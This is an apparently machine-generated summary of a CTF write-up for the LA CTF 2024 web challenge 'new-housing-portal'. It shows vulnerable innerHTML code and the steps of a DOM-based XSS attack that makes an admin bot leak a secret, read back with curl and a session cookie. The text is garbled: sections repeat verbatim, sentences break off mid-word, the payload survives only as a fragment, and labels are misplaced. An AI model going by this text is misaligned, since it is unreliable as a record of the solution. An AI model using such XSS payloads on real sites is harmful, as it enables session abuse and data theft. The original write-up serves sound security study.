# new-housing-portal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9D42A4C75E13F6E1`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2024/web/new-housing-portal/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/new-housing-portal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** LA CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam Contributor: @obeidat. 214 solves / 368 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam Contributor: @obeidat. 214 solves / 368 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for new-housing-portal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, curl, file

## Phases

### enumeration: Enumeration

Index page: When we go to /, it redirected us to /login/ with parameter err=login required. Alright then, let's register a new account! Burp Suite HTTP history: When we clicked the "SIGN UP" button, it'll send a POST request to /register with parameter name username, password, name, and deepestDarkestSecret. The response will set a new cookie called auth, and with header Location's value /, which redirects us to /. After registering, we can go to "Find Roomates" (The "Roomates" is typo'd) and "V

```bash
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/new-housing-portal)-[2024.02.19|12:02:51(HKT)]
└> file new-housing-portal.zip
new-housing-portal.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/new-housing-portal)-[2024.02.19|12:02:52(HKT)]
└> unzip new-housing-portal.zip
Archive:  new-housing-portal.zip
  inflating: Dockerfile
  inflating: package.json
  inflating: package-lock.json
   creating: src/
  inflating: src/index.html
   creating: src/finder/
  inflating: src/finder/index.html
  inflating: src/finder/style.css
  inflating: src/finder/index.js
  inflating: src/style.css
  inflating: src/server.js
   creating: src/request/
  inflating: src/request/index.html
  inflating: src/request/style.css
  inflating: src/request/index.js
   creating: src/login/
  inflating: src/login/index.html
  inflating: src/login/style.css
  inflating: src/login/index.js
```

**Expected:** [...]
const users = new Map();
[...]Payload:
users.set('samy', {
  username: 'samy',
  name: 'Samy Kamkar',
  deepestDarkestSecret: process.env.FLAG || '<REDACTED_FLAG>',
  password: <REDACTED_SECRET> || 'owo',
  invitations: [],
  registration: Infinity
});
[...]
...
[...]
app.get('/user', (req, res) => {
  const query = req.query.q;

  if (!users.has(query)) {
    res.json({ err: 'username not found' });
    return;
  }

  const { username, name } = users.get(query);

  res.json({ username, name });
});
[...]
...
[...]
    
      Payload:
        Username (enter to search)
        
      
      
      
        Name: 
        Username: 

        
          
          
        
      
    
    [...]
...
[...]
app.post('/finder', needsLogin, (req, res) => {
  const username = req.body.username?.trim();

  if (!users.has(username)) {
    res.redirec

### enumeration: Enumeration (command 2)

Index page: When we go to /, it redirected us to /login/ with parameter err=login required. Alright then, let's register a new account! Burp Suite HTTP history: When we clicked the "SIGN UP" button, it'll send a POST request to /register with parameter name username, password, name, and deepestDarkestSecret. The response will set a new cookie called auth, and with header Location's value /, which redirects us to /. After registering, we can go to "Find Roomates" (The "Roomates" is typo'd) and "V

```javascript
const $ = q => document.querySelector(q);

$('.search input[name=username]').addEventListener('keydown', (e) => {
  if (e.key === 'Enter') {
    location.search = '?q=' + encodeURIComponent(e.target.value);
  }
});

const params = new URLSearchParams(location.search);
const query = params.get('q');
if (query) {
  (async () => {
    const user = await fetch('/user?q=' + encodeURIComponent(query))
      .then(r => r.json());
    if ('err' in user) {
      $('.err').innerHTML = user.err;
      $('.err').classList.remove('hidden');
      return;
    }
    $('.user input[name=username]').value = user.username;
    $('span.name').innerHTML = user.name;
    $('span.username').innerHTML = user.username;
    $('.user').classList.remove('hidden');
  })();
}
```

**Expected:** [...]
const users = new Map();
[...]Payload:
users.set('samy', {
  username: 'samy',
  name: 'Samy Kamkar',
  deepestDarkestSecret: process.env.FLAG || '<REDACTED_FLAG>',
  password: <REDACTED_SECRET> || 'owo',
  invitations: [],
  registration: Infinity
});
[...]
...
[...]
app.get('/user', (req, res) => {
  const query = req.query.q;

  if (!users.has(query)) {
    res.json({ err: 'username not found' });
    return;
  }

  const { username, name } = users.get(query);

  res.json({ username, name });
});
[...]
...
[...]
    
      Payload:
        Username (enter to search)
        
      
      
      
        Name: 
        Username: 

        
          
          
        
      
    
    [...]
...
[...]
app.post('/finder', needsLogin, (req, res) => {
  const username = req.body.username?.trim();

  if (!users.has(username)) {
    res.redirec

### enumeration: Enumeration (command 3)

Index page: When we go to /, it redirected us to /login/ with parameter err=login required. Alright then, let's register a new account! Burp Suite HTTP history: When we clicked the "SIGN UP" button, it'll send a POST request to /register with parameter name username, password, name, and deepestDarkestSecret. The response will set a new cookie called auth, and with header Location's value /, which redirects us to /. After registering, we can go to "Find Roomates" (The "Roomates" is typo'd) and "V

```javascript
if (query) {
  (async () => {
    const user = await fetch('/user?q=' + encodeURIComponent(query))
      .then(r => r.json());
    if ('err' in user) {
      $('.err').innerHTML = user.err;
      $('.err').classList.remove('hidden');
      return;
    }
    $('.user input[name=username]').value = user.username;
    $('span.name').innerHTML = user.name;
    $('span.username').innerHTML = user.username;
    $('.user').classList.remove('hidden');
  })();
}
```

**Expected:** [...]
const users = new Map();
[...]Payload:
users.set('samy', {
  username: 'samy',
  name: 'Samy Kamkar',
  deepestDarkestSecret: process.env.FLAG || '<REDACTED_FLAG>',
  password: <REDACTED_SECRET> || 'owo',
  invitations: [],
  registration: Infinity
});
[...]
...
[...]
app.get('/user', (req, res) => {
  const query = req.query.q;

  if (!users.has(query)) {
    res.json({ err: 'username not found' });
    return;
  }

  const { username, name } = users.get(query);

  res.json({ username, name });
});
[...]
...
[...]
    
      Payload:
        Username (enter to search)
        
      
      
      
        Name: 
        Username: 

        
          
          
        
      
    
    [...]
...
[...]
app.post('/finder', needsLogin, (req, res) => {
  const username = req.body.username?.trim();

  if (!users.has(username)) {
    res.redirec

### exploitation: Exploitation

Armed with above information, we can now exfiltrate samy's deepestDarkestSecret! Payload: The above XSS payload will make the victim to send a new invite to our user. Then we can view our invitation and exfiltrate deepestDarkestSecret. Register a new user with XSS payload: Send the roomates finder link with our XSS user to the admin bot: Vulnerable DOM-based XSS URL: Profit: Beatified: Flag: <REDACTED_FLAG> Trivia: Samy Kamkar found a stored XSS vulnerability on MySpace ba

Documented artifact:
'}))">

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/new-housing-portal)-[2024.02.19|13:52:34(HKT)]
└> curl -s -H "Cookie: auth=s%3Asiunam321.iFI1fSuHn%2FEL82kiqJWOwsLCWpF%2Fts1HqJ4QesuNLi8" https://new-housing-portal.chall.lac.tf/invitation
{"invitations":[{"from":"siunam321","deepestDarkestSecret":"todo"},{"from":"siunam321","deepestDarkestSecret":"todo"},{"from":"samy","deepestDarkestSecret":"<REDACTED_FLAG>"}]}

### exploitation: Exploitation (command 2)

Armed with above information, we can now exfiltrate samy's deepestDarkestSecret! Payload: The above XSS payload will make the victim to send a new invite to our user. Then we can view our invitation and exfiltrate deepestDarkestSecret. Register a new user with XSS payload: Send the roomates finder link with our XSS user to the admin bot: Vulnerable DOM-based XSS URL: Profit: Beatified: Flag: <REDACTED_FLAG> Trivia: Samy Kamkar found a stored XSS vulnerability on MySpace ba

Documented artifact:
POST /register HTTP/2
Host: new-housing-portal.chall.lac.tf
Content-Type: application/x-www-form-urlencoded

username=xss_user&password=<REDACTED_SECRET>

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/new-housing-portal)-[2024.02.19|13:52:34(HKT)]
└> curl -s -H "Cookie: auth=s%3Asiunam321.iFI1fSuHn%2FEL82kiqJWOwsLCWpF%2Fts1HqJ4QesuNLi8" https://new-housing-portal.chall.lac.tf/invitation
{"invitations":[{"from":"siunam321","deepestDarkestSecret":"todo"},{"from":"siunam321","deepestDarkestSecret":"todo"},{"from":"samy","deepestDarkestSecret":"<REDACTED_FLAG>"}]}

### exploitation: Exploitation (command 3)

Armed with above information, we can now exfiltrate samy's deepestDarkestSecret! Payload: The above XSS payload will make the victim to send a new invite to our user. Then we can view our invitation and exfiltrate deepestDarkestSecret. Register a new user with XSS payload: Send the roomates finder link with our XSS user to the admin bot: Vulnerable DOM-based XSS URL: Profit: Beatified: Flag: <REDACTED_FLAG> Trivia: Samy Kamkar found a stored XSS vulnerability on MySpace ba

Documented artifact:
https://new-housing-portal.chall.lac.tf/finder/?q=xss_user

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/new-housing-portal)-[2024.02.19|13:52:34(HKT)]
└> curl -s -H "Cookie: auth=s%3Asiunam321.iFI1fSuHn%2FEL82kiqJWOwsLCWpF%2Fts1HqJ4QesuNLi8" https://new-housing-portal.chall.lac.tf/invitation
{"invitations":[{"from":"siunam321","deepestDarkestSecret":"todo"},{"from":"siunam321","deepestDarkestSecret":"todo"},{"from":"samy","deepestDarkestSecret":"<REDACTED_FLAG>"}]}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2024/web/new-housing-portal/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/new-housing-portal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
